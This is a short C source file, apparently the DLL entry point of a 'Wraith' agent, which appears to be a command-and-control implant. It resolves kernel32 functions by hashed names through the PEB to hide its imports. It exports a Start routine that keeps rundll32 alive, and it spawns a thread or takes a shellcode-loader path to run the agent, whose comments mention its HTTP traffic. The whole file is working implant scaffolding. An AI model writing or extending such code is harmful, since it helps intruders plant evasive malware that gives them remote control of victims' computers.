#include <Wraith.h>

#ifndef SHELLCODE
/* Export this for rundll32 or any other program that requires and exported functions */
DLLEXPORT VOID Start( )
{
    /* prevent exiting if started using rundll32 or something */
    PVOID Kernel32  = LdrModulePeb( H_MODULE_KERNEL32 );
    VOID ( WINAPI *DoSleep ) (
        DWORD
    ) = LdrFunctionAddr( Kernel32, H_FUNC_SLEEP );

    // calling sleep lowers the CPU consumed in this loop
    while ( TRUE ) {
        DoSleep( 24 * 60 * 60 * 1000 );
    }
}

/* the dll got mapped by a real loader so the teb parking happens on
 * this thread like everywhere else */
static DWORD WINAPI WraithThread( PVOID ModuleInst )
{
    WraithMain( ModuleInst, NULL );
    return 0;
}
#endif

/* this is our entrypoint for the Dll (also for shellcode) */
DLLEXPORT BOOL WINAPI DllMain(
    IN     HINSTANCE hDllBase,
    IN     DWORD     Reason,
    _Inout_ LPVOID    Reserved
) {
    PVOID Kernel32 = NULL;
    HANDLE ( WINAPI *NewThread ) (
            LPSECURITY_ATTRIBUTES,
            SIZE_T,
            LPTHREAD_START_ROUTINE,
            LPVOID,
            DWORD,
            LPDWORD
    ) = NULL;

    if ( Reason == DLL_PROCESS_ATTACH )
    {
#ifdef SHELLCODE
        /* we dont need to make a new thread since we get loaded by our
         * shellcode loader stub. it calls the entry directly */
        /* a proper loader maps the sections with the right protections
         * already and the agent never writes its own image */
        WraithMain( hDllBase, Reserved );
#else
        /* winhttp does not like http requests from inside DllMain
         * (ERROR_INVALID_STATE) so start our own thread and return.
         * the thread only carries one pointer so wrap it */
        Kernel32  = LdrModulePeb( H_MODULE_KERNEL32 );
        NewThread = LdrFunctionAddr( Kernel32, H_FUNC_CREATETHREAD );

        NewThread( NULL, 0, C_PTR( WraithThread ), hDllBase, 0, NULL );
#endif
        return TRUE;
    }

    return FALSE;
}
